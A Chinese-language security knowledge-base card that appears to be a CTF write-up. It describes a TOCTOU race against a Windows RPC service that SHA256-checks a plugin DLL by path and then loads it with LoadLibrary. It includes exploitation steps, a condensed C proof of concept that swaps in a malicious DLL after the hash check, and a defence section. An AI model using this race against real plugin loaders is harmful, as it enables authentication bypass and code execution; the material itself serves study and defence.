---
id: binary-pwn-windows-plugin-sha256-check-loadlibrary-toctou-replace
title: Windows 插件认证的 SHA256 校验与 LoadLibrary 之间 TOCTOU：先让合法插件路径通过哈希校验，加载前把同一路径覆盖为恶意 DLL（Code Replacement Attack）
type: scenario
domain: binary
path: binary/pwn
technique: plugin-hash-check-then-loadlibrary-toctou-file-replace
tags:
- windows
- toctou
- race-condition
- loadlibrary
- sha256
- dll-replacement
- rpc
- authentication-bypass
- pwn
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1449
  verified_at: '2026-12-21T02:14:08+08:00'
  notes: 已对照原文 PWN 第一题文字与完整 RPC 客户端 PoC 核对：server.exe 为 ncalrpc RPC 服务，认证分账号密码（比对 c:\ctf\password.txt）与插件认证（相对路径→sha256 比对→LoadLibrary 调 auth）；先 CopyFile 合法插件到用户可写目录、Sleep(15) 后 CreateFile 独占（dwShareMode=0, FILE_FLAG_NO_BUFFERING）覆盖为恶意 DLL、循环直到回复首字符不为 'N'，均与原文代码一致；卡内用户名/路径占位；原文未给版本；dedup 除自身外唯一 related（DarkPulsar lsass hook 0.8827）机制无关，其余 new，成立；未本地复现。
url: /docs/binary/pwn/binary-pwn-windows-plugin-sha256-check-loadlibrary-toctou-replace/
draft: false
kb_aliases:
- Code Replacement Attack
- 哈希校验后 LoadLibrary 竞态替换
- 插件认证 TOCTOU
- SHA256 校验与加载时间窗
- DLL 替换绕过插件认证
- RPC 插件路径 认证绕过
---

## 一句话结论

认证服务对「插件 DLL 的相对路径」做 SHA256 比对，通过后再 `LoadLibrary` 调用插件导出函数；校验与加载是两次独立的按路径文件访问。把合法插件复制到可写目录并提交该路径（哈希匹配），在服务完成哈希校验后、`LoadLibrary` 取文件前，用独占方式把同一路径覆盖为攻击者的恶意 DLL，服务就会加载恶意插件、直接通过认证。

## 原理

- **TOCTOU（检查-使用时间窗）**：`sha256(path)` 读取的是一时刻的文件内容；`LoadLibrary(path)` 是稍后按同一路径重新打开文件。两次访问之间若路径内容可被改写（目录可写、无锁、无共享保护），校验结论就与被加载的内容脱节，即「合法插件通过校验 → 加载的却是被替换的文件」。
- **目标的结构**（逆向 server.exe 得知）：一个 RPC 服务（ncalrpc 端点），可开启 authentication 服务并经管道交互；认证有两种：① 账号密码（比对 `c:\ctf\password.txt`，在沙箱里拿不到）；② 插件认证：提交插件相对路径 → 比较其 SHA256 是否等于硬编码期望值 → 相等则 `LoadLibrary` 并调用插件 `auth` 函数。
- **为什么选手能写文件**：选手的 PE 与认证服务运行在同一宿主环境，存在选手可写的目录（如用户目录），可先 `CopyFile` 合法插件过去使哈希匹配，再在窗口内覆盖它。
- **关键技巧**：
  - 先写入**合法插件**到目标路径，让 SHA256 校验通过；
  - 服务进入校验/加载之间，用 `CreateFile(..., dwShareMode=0, FILE_FLAG_NO_BUFFERING)` 独占打开并 `WriteFile` 覆盖为资源里藏的恶意 DLL（`Sleep(15)` 左右是原文实测窗口；共享模式 0 确保能写）；
  - 服务器 `LoadLibrary` 加载同一路径时拿到的已是恶意 DLL，其 `auth` 函数直接返回成功；
  - 循环重试整个 RPC 会话直到返回非 `'N'`（认证失败）为止。
- **同类的弱模式**：「先 verify(path) 再 load(path)」的插件/模块认证普遍有此问题；变体还有符号链接交换、rename 交换等。

## 触发条件

- 服务端存在「按路径校验哈希/签名后再按路径加载（LoadLibrary/dlopen）」的插件或模块认证，校验与加载之间无句柄绑定/无文件锁。
- 插件可放在攻击者可写目录（同用户沙箱内可写）。
- 攻击者能与服务并发行事（RPC 接口 + 本地文件写）。

## 利用步骤

1. 逆向 server.exe / RPC 接口（`RpcStringBindingCompose(L"ncalrpc", L"<endpoint>")`）：找出开启 authentication 会话的方法（`RemoteOpen`/`Spawn` 等）与插件认证选项（原文为写 4 字节 `option=2`）。
2. 准备可写目录中的目标路径（如 `..\..\Users\<user>\AppData\LocalLow\x.dll`），先 `CopyFile` 合法插件（原文为 `auth_plugins\fail_plugin.dll`）到该路径。
3. 通过管道写入「路径长度 + 路径字符串」提交插件认证。
4. `Sleep` 约 15ms（等待服务完成 SHA256 校验），用 `CreateFile(target, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_FLAG_NO_BUFFERING, NULL)` 打开并 `WriteFile` 覆盖为恶意 DLL（从自身资源段取出）。
5. 读取认证回复：以 `'N'` 开头则重开 RPC 会话重试；成功即通过认证拿到 flag。

## PoC

```c
// 精简自原文（RPC 客户端循环；省略异常宏与部分参数）
wchar_t *target = L"C:\\Users\\<user>\\AppData\\LocalLow\\x.dll";
char plugin_path[] = "..\\..\\Users\\<user>\\AppData\\LocalLow\\x.dll";
for (;;) {
    RemoteOpen(&ctx);
    CopyFile(L"C:\\ctf\\auth_plugins\\fail_plugin.dll", target, 0); // 1) 合法插件过哈希
    Spawn(ctx, &in, &out);
    DWORD option = 2; WriteFile(in, &option, 4, &tmp, NULL);        // 2) 选插件认证
    DWORD len = strlen(plugin_path) + 1;
    WriteFile(in, &len, 4, &tmp, NULL);
    WriteFile(in, plugin_path, len, &tmp, NULL);                    // 3) 提交路径

    Sleep(15);                                                       // 4) 等校验完成
    HANDLE h = INVALID_HANDLE_VALUE;
    while (h == INVALID_HANDLE_VALUE)
        h = CreateFile(target, GENERIC_READ|GENERIC_WRITE, 0, 0,
                       OPEN_EXISTING, FILE_FLAG_NO_BUFFERING, 0);
    WriteFile(h, evil_dll, evil_size, &tmp, 0);                      // 5) 覆盖为恶意 DLL
    CloseHandle(h);

    ReadFile(out, &outsize, 4, &tmp, NULL);                          // 6) 读认证结果
    // ... 读 outsize 字节；若不以 'N' 开头则成功退出循环
    RemoteClose(&ctx);
}
```

## 变体与关联

- 同类竞态：[[binary-pwn-multithread-check-sleep-use-race-flag-read]]（file_read 线程 strstr 检查后 sleep 再 open，主循环改文件）；[[mobile-android-contentprovider-openfile-symlink-toctou-canonical-bypass]]（canonical 校验后 symlink 交换）。
- 变体：不覆盖原文件而是替换成符号链接/硬链接指向恶意 DLL；或在校验后改名交换两个文件。
- 边界：校验与加载用同一已打开文件句柄（先 `CreateFile` 再校验句柄、`LoadLibraryEx` 用已加载模块）时该竞态失效。

## 检测与防御

- 打开一次文件后基于**同一句柄**做哈希与加载（或把文件复制到服务独占的临时位置并锁定）；加载前对目录设权限，只允许服务写插件。
- 不要以「SHA256 相等」作为认证凭据（应改用签名校验 + 不可写路径）；对插件路径做目录边界校验并拒绝用户可控目录。
- 检测：认证日志里同一路径短时间内被反复校验/加载；插件目录文件哈希在校验后变更；用户目录 DLL 被 `LoadLibrary`。
